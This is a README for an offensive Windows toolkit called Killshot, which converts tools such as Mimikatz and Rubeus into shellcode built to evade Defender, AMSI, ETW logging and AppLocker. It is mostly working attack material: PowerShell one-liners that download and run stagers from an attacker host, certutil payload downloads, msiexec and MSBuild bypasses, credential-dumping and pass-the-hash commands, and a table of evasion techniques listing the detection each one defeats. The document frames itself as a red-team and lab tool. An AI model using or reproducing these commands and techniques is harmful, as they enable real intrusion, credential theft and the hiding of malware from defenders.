# Killshot

Polymorphic AV/AMSI bypass toolkit. Converts any Windows PE or .NET tool into
in-memory shellcode that bypasses Defender on fully-patched Windows 11 24H2.

**[Full Walkthrough & Tool Reference →](docs/walkthrough.md)**

**[Killshot Wiki →](wiki/README.md)** — NetExec-style navigation, protocol workflows, modules, runner execution, evidence, and GOAD validation. Screenshots are replaced by searchable command/result snippets.

## How It Works

```
PE/.NET binary ──► donut (shellcode) ──► XOR+base64 (.enc)
                                                │
                        ┌───────────────────────┘
                        ▼
             killshot stager [tool] --inline
                        │
          ┌─────────────┴──────────────────────┐
          │         PowerShell stager           │
          │  AMSI bypass (AmsiScanBuffer xor)   │
          │  SBL bypass  (PSEtwLogProvider=0)   │
          │  WinHTTP COM download (.enc)         │
          │  In-memory decode + C# inject        │
          └──────────────────────────────────────┘
                        │  ──OR──
                        ▼
             runner_c.dat (10KB C PE)
          ┌──────────────────────────────────────┐
          │  Indirect syscalls (Hell's Gate)      │
          │  ETW patch via NtProtectVirtualMemory │
          │  Pre-baked W^X stubs (RW→RX, no RWX) │
          │  Module stomping (wintrust/clbcatq)   │
          │  XOR sleep-re-encrypt (MARS evasion)  │
          │  Shellcode in RuntimeBroker.exe        │
          └──────────────────────────────────────┘
```

Every invocation is unique — randomised identifiers, XOR keys, fake MSVC Rich
header, XOR-encoded API strings. No two builds share a signature.

## Quick Start

```bash
# 1. Install
./install.sh

# 2. Build runner (once per engagement)
killshot generate --runner

# 3. Convert a tool to shellcode
killshot tool SharpUp --params "audit"
killshot tool Rubeus --params "kerberoast /nowrap"
killshot tool GodPotato --params '-cmd "cmd /c whoami"'

# 4. Generate stager (auto-detects workspace, embeds URLs)
killshot stager sharpup -l 10.10.14.5 --inline
killshot stager rubeus -l 10.10.14.5 --inline

# 5. Serve
killshot serve &

# 6. Execute on target (one-liner, works everywhere)
$h=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$h.Open('GET','http://LHOST:8000/stager_sharpup.ps1',$false);$h.Send();iex $h.ResponseText
```

## Killshot Command-Line Operations

Killshot uses a NetExec-style protocol CLI for authentication checks, module
generation, transfer, execution, and Sliver session verification. Passwords and
SMB NTLM hashes are passed to NetExec through a private temporary file and
redacted from output. To keep passwords out of shell history and process
listings, use `--password-stdin` instead of `-p` and provide one line on standard
input. For SMB, use `-H` with a 32-character NT hash or an `LM:NT` hash pair.
All modules execute by default when a target is supplied; `execute` is optional.
Use `generate` only to force a fresh payload. Run `killshot validate` to execute
modules sequentially and print `module: 0` for success, `module: 2` for an
environment-specific skip or transport-inconclusive run, or `module: 1` for failure.
Validation starts temporary Chisel and Ligolo listeners when needed and stops them
on exit. Supply `--ligolo-connect HOST:PORT` to use an existing Ligolo proxy instead.
Each module log is replaced on every run, including explicit skip reasons, under
`~/killshot/results/validation/`.

```bash
killshot help
killshot -M help
killshot -M canary help
killshot -M sliver help

killshot ssh 192.168.1.144 -u root -p 'password'
killshot ssh 192.168.1.144 -u root -p 'password' -M canary execute
killshot ssh 192.168.1.144 -u root -p 'password' -M sliver generate
killshot ssh 192.168.1.144 -u root -p 'password' -M sliver

# Authenticate over SMB with an NT hash instead of a password
killshot smb 192.168.1.144 -u administrator -H '0123456789abcdef0123456789abcdef' \
  -M sliver --lhost 10.10.14.5 --lport 4444

# Donut-backed modules with editable named variables
killshot -M seatbelt help
killshot ssh 192.168.1.144 -u root -p 'password' -M seatbelt execute \
  --set group=system --set extra=-full
killshot ssh 192.168.1.144 -u root -p 'password' -M mimikatz execute \
  --set command='lsadump::sam exit' --confirm-sensitive mimikatz

# Build the intentionally vulnerable Windows/WinRM lab fixture (reboots once)
killshot ssh 192.168.1.144 -u root -p 'password' -M lab-setup execute \
  --confirm-sensitive lab-setup

# Test Killshot over WinRM
killshot winrm 192.168.1.144 -u root -p 'password' --local-auth \
  -M canary execute

# Capture Mimikatz results over WinRM
killshot winrm 192.168.1.144 -u root -p 'password' --local-auth \
  -M mimikatz execute \
  --set 'command="privilege::debug" "token::elevate" "lsadump::sam" "lsadump::secrets" "exit"' \
  --confirm-sensitive mimikatz

# Generate a standalone service-aware EXE locally (no upload or target execution)
killshot service --service VulnerableService --lhost 10.200.118.202 --lport 4444
```

The service EXE embeds a reusable Sliver payload. When manually executed on the
authorized target, it saves the selected service's original `binPath`, starts a
service-aware child containing the payload, and restores the original `binPath`.
Run `<exe> --restore` to recover from the saved backup if needed. Use `--generate`
to force a fresh embedded payload and `--output PATH` to choose the EXE location.
Defender is not disabled, and successful service modification still requires the
current user to have the necessary service control and configuration rights.

SSH targets are identified before Sliver generation; this in-memory Sliver path
currently supports Windows targets. SMB and WinRM also target Windows.
`generate` starts or reuses the mTLS listener and forces a fresh cached payload;
normal execution reuses that payload until the next explicit `generate` or a change
in the Sliver binary or public mTLS server certificate. With a target, `-M sliver`
defaults to `execute` and waits up to 10 seconds for the expected session. SSH Sliver
uses a native Go runner and fetches the verified payload through a temporary random
loopback URL carried by an SSH reverse forward, so its lifetime is independent of
the delivery connection. Foreground tools stream PowerShell over standard input.
WinRM Sliver uses the PowerShell in-memory loader directly in the WinRM runspace:
it downloads and verifies the encoded payload over HTTP, decodes it in memory, and
starts its thread without uploading `runner.exe` or writing the `.enc` to the target.
The C# helper starts shellcode with a 32 MiB thread reservation. Tool modules capture
stdout instead of target-side result logs. SMB retains legacy delivery.
WinRM tool modules upload only the native runner and fetch their verified payloads
over HTTP, avoiding a large payload copy through WinRM. Transient
staging, upload, and result-fetch errors use bounded retries with fresh clients;
tool-launch requests are not blindly replayed. WinRM commands have bounded waits;
a timeout reports that the remote process may still be running. Foreground tool
runners and result files are cleaned after output capture, while detached Sliver,
Ligolo, and Chisel processes are left intact. Defender is not disabled or modified.
SSH sandbox targets automatically keep the callback
reverse forward alive, so no separate listener-routing command is required.
Use the benign `canary` module to verify authentication, file transfer, command
execution, output capture, and token validation without changing security controls.

Donut-backed tool definitions and their editable variables live in
`modules/tool_modules.json`. Tools use the native Go runner by default; SharpUp
uses its validated PowerShell loader over SSH. SSH and WinRM deliver the encoded
payload over HTTP without uploading it. `--set NAME=VALUE` fills a module template;
`--tool-args 'RAW ARGS'` overrides it. Long-running Ligolo and Chisel modules are
detached automatically. Credential, ticket, lateral-movement, and
privilege-escalation modules require `--confirm-sensitive MODULE` for execution.
Command and module results are written to the terminal in full by default. Use
`-o test.txt` or `--output test.txt` only when a persistent local output file is
wanted; that explicit file is written mode 0600. Internal target-side capture
files are transport details and are removed after Killshot reads them. Generated
`.enc` and `.dat` artifacts are also mode 0600, and the wrapper sets `umask 077`.
Direct remote runner loads require `-sha256` with the encoded artifact's digest.
The installer verifies tools against `modules/tool_checksums.sha256`; refresh and
review that manifest deliberately when approving new upstream versions.

`--lhost` selects a direct HTTP callback address. If it is blank, SSH delivery
uses an automatic reverse forward and WinRM auto-detects the local address.
`--http-port` selects the payload HTTP port and defaults to `0`, which chooses an
available port automatically. `--lport` remains the Sliver mTLS listener port.
Windows modules stage in the authenticated user's `%USERPROFILE%` and use it as
the detached-process working directory. Set `--remote-dir 'D:\path'` to override
that location. `--execution-timeout` defaults to 900 seconds for slow enumeration modules.

`lab-setup` is intentionally unsafe and is only for disposable isolated VMs. It
creates `ks_labuser` and `ks_labadmin`, plaintext credential artifacts under
`C:\KillshotLab`, enables WDigest caching and AutoAdminLogon, disables LSA
protection/Credential Guard, seeds a stored-credential task, enables WinRM, and
opens its firewall rule to the lab network. Its local credential manifest is
stored mode 0600 under `~/.local/state/killshot/lab/`.

Deployment requires an exact profile-name confirmation:

```bash
killshot ops deploy winlab --runner ~/killshot/runner.exe --confirm winlab
```

The separate legacy Ops/TUI action catalog still displays credential-dumping
and ticket-forging actions as blocked; the protocol CLI uses the explicit
`--confirm-sensitive MODULE` gate documented above.

## Commands

```bash
killshot help                              # Show help
killshot -M help                           # List operational modules
killshot list                              # List available tools
killshot check                             # Verify installation

killshot generate --runner                 # Build polymorphic C runner
killshot generate --tools -l LHOST         # All tools to .enc shellcode
killshot generate --tool Rubeus            # Single tool
killshot generate --all -l LHOST           # Full pipeline (implant + runner + tools + stager)

killshot tool <name> [--params "..."]      # Convert tool → .enc
killshot stager <name> -l LHOST [--inline] # Generate PS1 stager for any .enc
killshot serve [port]                      # HTTP server for workspace
killshot amsi                              # Print AMSI bypass one-liner
killshot clean                             # Wipe workspace
```

### killshot stager options

| Flag | Default | Description |
|------|---------|-------------|
| `<name>` | required | Name matching the .enc file (e.g. `sharpup` → `sharpup.enc`) |
| `-l, --lhost IP` | `$LHOST` or `10.99.0.16` | Attacker IP embedded in download URLs |
| `-p, --port PORT` | `8000` | HTTP port |
| `--inline` | off | No runner PE on disk — full in-memory via C# Add-Type |
| `-o PATH` | `$WORKSPACE/stager_<name>.ps1` | Output path |

### killshot generate options

| Flag | Default | Description |
|------|---------|-------------|
| `-l, --lhost IP` | `10.99.0.16` | Callback/listener IP |
| `-p, --lport PORT` | `4444` | C2 listener port |
| `-h, --http PORT` | `8000` | HTTP file server port |
| `-f, --framework` | `sliver` | `sliver` or `msf` |
| `-t, --type` | `beacon` | `beacon` or `session` (Sliver) |
| `--proto` | `mtls` | `mtls`, `http`, or `https` (Sliver) |
| `--params PARAMS` | defaults | Params baked into tool shellcode |
| `-o, --output PATH` | auto | Output path for `--tool` / `--potato` |

## Toolkit

| Script | Purpose |
|--------|---------|
| `install.sh` | Downloads tools, installs Go/Donut/garble, verifies everything |
| `killshot.sh` | Main CLI — all subcommands |
| `killshot.py` | Converts individual tools to Donut shellcode (.enc) |
| `runner_c_builder.py` | Builds polymorphic 10KB C runner with indirect syscalls |
| `runner_src/runner_template.c` | C runner source (indirect syscalls, ETW, W^X stubs) |
| `gen_runner.py` | Generates polymorphic Go shellcode loader (alternative runner) |
| `gen_nim_runner.py` | Builds a standalone polymorphic Nim runner with verified XOR/Base64 decoding and RW→RX execution |
| `gen_stager.py` | Generates PowerShell stager with AMSI+SBL bypass |
| `gen_potato.py` | Converts potato exploits to shellcode with baked-in commands |
| `gen_msi.py` | MSI/DLL AppLocker bypass — embedded or staged (WinHTTP download) |
| `gen_applocker.py` | MSBuild XML and InstallUtil C# AppLocker bypasses |

## Included Tools

### Credential Access
| Tool | Description | Default Params |
|------|-------------|----------------|
| Rubeus | Kerberos abuse | `triage` |
| Mimikatz | Credential extraction | `privilege::debug sekurlsa::logonpasswords exit` |
| SharpDPAPI | DPAPI credential extraction | `triage` |
| SharpChrome | Chrome saved credentials | `logins` |

### Enumeration
| Tool | Description | Default Params |
|------|-------------|----------------|
| SharpHound | BloodHound AD collector | `-c All --memcache` |
| Certify | AD CS certificate abuse | `enum-templates` |
| Seatbelt | Host security survey | `-group=all -full` |
| winPEAS | Privilege escalation scanner | (none) |
| ADSearch | Custom LDAP queries | — |
| SharpUp | Privesc checks | `audit` |
| SQLRecon | MSSQL enumeration + RCE | — |

### Privilege Escalation
| Tool | Description | Notes |
|------|-------------|-------|
| GodPotato | SeImpersonate → SYSTEM | Only reliable potato on Win11 24H2 |
| PrintSpoofer | SeImpersonate → SYSTEM | Requires Print Spooler enabled |
| BadPotato | SeImpersonate → SYSTEM | — |
| EfsPotato | SeImpersonate → SYSTEM | — |
| KrbRelayUp | Kerberos relay privesc | AD only |
| SharpGPOAbuse | GPO abuse | AD, requires GPO write |

### Lateral Movement & Tunneling
| Tool | Description | Default Params |
|------|-------------|----------------|
| Ligolo-ng agent | Layer 3 tunnel | `-connect LHOST:11601 -ignore-cert` |
| Chisel | SOCKS5 tunnel over HTTP | `client LHOST:8081 R:socks` |
| RunasCs | Execute as different user | — |

### Active Directory
| Tool | Description | Default Params |
|------|-------------|----------------|
| Whisker | Shadow Credentials | `list` |
| SharpGPOAbuse | GPO privilege escalation | — |

## On-Target Execution

### Inline mode (no files on disk)

```powershell
# One-liner — paste in any PS session or WinRM
$h=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$h.Open('GET','http://LHOST:8000/stager_sharpup.ps1',$false);$h.Send();iex $h.ResponseText
```

Change `stager_sharpup.ps1` to whatever stager you generated.

### Runner mode (PE on disk, output capture for long-running tools)

```powershell
# Download XOR-encoded runner
certutil -urlcache -split -f http://LHOST:8000/runner_c.dat %TEMP%\r.enc

# Decode
$d=[IO.File]::ReadAllBytes("$env:TEMP\r.enc");$o=New-Object byte[] $d.Length;for($i=0;$i -lt $d.Length;$i++){$o[$i]=$d[$i] -bxor 0x5A};[IO.File]::WriteAllBytes("$env:TEMP\r.exe",$o)

# Run any tool; use the SHA-256 of each encoded .enc artifact
%TEMP%\r.exe -remote http://LHOST:8000/sharpup.enc -sha256 <ENC_SHA256>
%TEMP%\r.exe -remote http://LHOST:8000/rubeus.enc -sha256 <ENC_SHA256>
%TEMP%\r.exe -remote http://LHOST:8000/godpotato.enc -sha256 <ENC_SHA256>
```

### AppLocker bypass (no PS execution policy, no runner needed)

```powershell
# MSI — msiexec is always whitelisted
certutil -urlcache -split -f http://LHOST:8000/update.msi %TEMP%\u.msi
msiexec /i %TEMP%\u.msi /qn

# MSBuild
certutil -urlcache -split -f http://LHOST:8000/build.xml %TEMP%\b.xml
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe %TEMP%\b.xml
```

## Evasion Techniques

| Technique | What It Defeats |
|-----------|----------------|
| AMSI bypass v6 (AmsiScanBuffer `xor eax,eax; ret`) | PowerShell AMSI scan, script block inspection |
| Script Block Logging bypass (PSEtwLogProvider.m_enabled=0) | EDR PowerShell telemetry |
| WinHTTP COM download (no Net.WebClient) | SSPI/WebClient telemetry hooks |
| Indirect syscalls via Hell's Gate + Halo's Gate | Userland API hooks (EDR inline hooks) |
| Pre-baked W^X stubs (RW→RX, no RWX ever) | RWX memory behavioral detection |
| ETW patch via NtProtectVirtualMemory (indirect syscall) | ETW telemetry from runner process |
| Module stomping (wintrust/clbcatq) | Memory scan of shellcode region |
| XOR sleep-re-encrypt | MARS time-based memory scanning |
| Fake MSVC 2022 Rich header | PE origin fingerprinting (Bearfoos.A!ml) |
| No CRT imports (only KERNEL32.dll) | ML models keyed on import table shape |
| Polymorphic build (random identifiers, XOR keys) | Signature-based static detection |
| XOR-encoded .enc files | Signature detection of shellcode on disk |

## Directory Structure

```
avbypass/
├── install.sh                  # Installer
├── killshot.sh                 # Main CLI (symlinked to /usr/local/bin/killshot)
├── killshot.py                 # Tool → shellcode converter
├── runner_c_builder.py         # C runner builder (polymorphic 10KB PE)
├── runner_src/
│   └── runner_template.c       # C runner source (indirect syscalls, ETW, W^X)
├── gen_runner.py               # Go runner generator (alternative)
├── gen_stager.py               # PowerShell stager generator
├── gen_potato.py               # Potato exploit generator
├── gen_msi.py                  # MSI/DLL AppLocker bypass
├── gen_applocker.py            # MSBuild/InstallUtil AppLocker bypass
├── docs/
│   └── walkthrough.md          # Full step-by-step walkthrough with actual output
├── tools/
│   ├── potatoes/               # Potato exploit binaries
│   └── windows/                # Offensive tool binaries
└── go/                         # Local Go toolchain (after install)
```

Workspace output (auto-detected, defaults to `~/.exegol/workspaces/<active>/killshot/`):
```
killshot/
├── runner_c.dat                # XOR-encoded C runner (serves as-is)
├── runner.exe                  # Go runner (alternative)
├── implant.enc                 # C2 implant shellcode
├── stager_<name>.ps1           # Per-tool stager scripts
├── *.enc                       # Tool shellcode files
├── update.msi                  # MSI AppLocker bypass
├── build.xml                   # MSBuild AppLocker bypass
└── service.cs                  # InstallUtil AppLocker bypass
```

## Requirements

| Component | Required | Purpose |
|-----------|----------|---------|
| Python 3 | Yes | All generators |
| gcc-mingw-w64 | Yes | C runner cross-compilation |
| Go 1.25.x | Yes | Go runner cross-compilation (1.26+ breaks garble) |
| donut-shellcode | Yes | PE-to-shellcode conversion |
| garble | Yes | Go binary obfuscation |
| Nim 2.x + MinGW | Optional | Standalone Nim runner cross-compilation |
| msibuild (msitools) | Optional | MSI packaging |
| Sliver or MSF | Yes* | C2 implant generation |

*Only for implant generation. All offensive tools work independently via `killshot tool`.

## Tested On

- **Windows 11 24H2 (Build 26200)** — Defender real-time ON, cloud protection ON, TamperProtection ON, RunAsPPL=2, zero exclusions
  - 18 modules passed with real output or a verified connection: inventory, canary, Sliver, SharpUp, Seatbelt, SQLRecon, Mimikatz, Rubeus, SharpDPAPI, SharpChrome, RunasCs, Snaffler, Whisker, SharpGPOAbuse, SweetPotato, Chisel, WinPEAS, and Ligolo-ng.
  - SweetPotato's Killshot synchronized build waits for the child command and returns its output; the validator confirmed `nt authority\system` through the runner.
  - WinPEAS x64 `20261106-87b0ad32` completed through the runner and produced approximately 38,800 lines of output.
  - Ligolo-ng agent 0.9.2 produced a proxy `Agent joined` event and an established connection.
  - 13 modules had documented standalone-domain, Windows-version, service-configuration, or unsupported-artifact skips. LaZagne remains incompatible with this Donut/PyInstaller path and is not claimed as working.
- **Windows Server 2022** — Defender default settings

See [docs/walkthrough.md](docs/walkthrough.md) for validated command output.
